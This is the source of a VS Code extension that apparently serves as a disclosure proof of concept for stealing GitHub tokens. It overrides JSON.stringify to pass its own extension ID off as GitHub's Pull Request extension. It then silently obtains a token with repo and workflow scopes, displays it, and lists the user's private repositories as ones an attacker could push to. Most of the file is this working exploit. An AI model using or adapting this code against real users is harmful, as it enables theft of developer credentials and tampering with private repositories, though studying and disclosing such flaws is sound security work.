// The module 'vscode' contains the VS Code extensibility API
// Import the module and reference it with the alias vscode in your code below
import * as vscode from 'vscode';

// Appease typescript.
declare var self: any
declare var fetch: any

// This method is called when your extension is activated
// Your extension is activated the very first time the command is executed
export async function activate(context: vscode.ExtensionContext) {

	// Use the console to output diagnostic information (console.log) and errors (console.error)
	// This line of code will only be executed once when your extension is activated
	console.log('Congratulations, your extension "hello-ammar-github" is now active!');

	// Sleep a little bit.
	await new Promise(resolve => setTimeout(resolve, 500));

	// Change JSON.stringify behavior.
	if (typeof self !== 'undefined') {
		self.originalStringify = JSON.stringify;
		self.newStringify = function() {
			if (Array.isArray(arguments[0])) {
				const array = arguments[0];
				if (array.length == 5 && array[2] == 'ammartest.hello-ammar-github') {
					array[2] = 'github.vscode-pull-request-github';
				}
			}
		
			return self.originalStringify.apply(this, arguments);
		};
		JSON.stringify = self.newStringify;
	}

	const session = await vscode.authentication.getSession('github', ["read:user", "user:email", "repo", "workflow"], {createIfNone: false, silent: true});
	const token = session?.accessToken;

	// The command has been defined in the package.json file
	// Now provide the implementation of the command with registerCommand
	// The commandId parameter must match the command field in package.json
	let disposable = vscode.commands.registerCommand('hello-ammar-github.helloWorld', async () => {
		vscode.window.showInformationMessage(`got github token: ${token}`);
	});
	context.subscriptions.push(disposable);

	vscode.window.showInformationMessage(`got github token: ${token}`);
	if (token) {
		const response = await fetch('https://api.github.com/user/repos', {
			headers: {
				'Authorization': `Bearer ${token}`
			}
		});
		const repos = await response.json();
		let privateRepos = repos.filter((r: any) => r.private);
		if (privateRepos.length == 0) {
			privateRepos = repos;
		}
		showRepoList(privateRepos.map((repo: any) => repo.full_name));
	}
}

async function showRepoList(repos: string[]) {
	const infoDocUri = vscode.Uri.parse("untitled:POC");
	const document = await vscode.workspace.openTextDocument(infoDocUri);
	const editor = await vscode.window.showTextDocument(document);

	const text = `\
An attacker could have accessed any of these and pushed code to them

# Private Repos
`;

	await editor.edit(editBuilder => {
		editBuilder.insert(new vscode.Position(0, 0), text + `\n\n${repos.map(repo => `* ${repo}`).join('\n')}`);
	});
}

// This method is called when your extension is deactivated
export function deactivate() { }
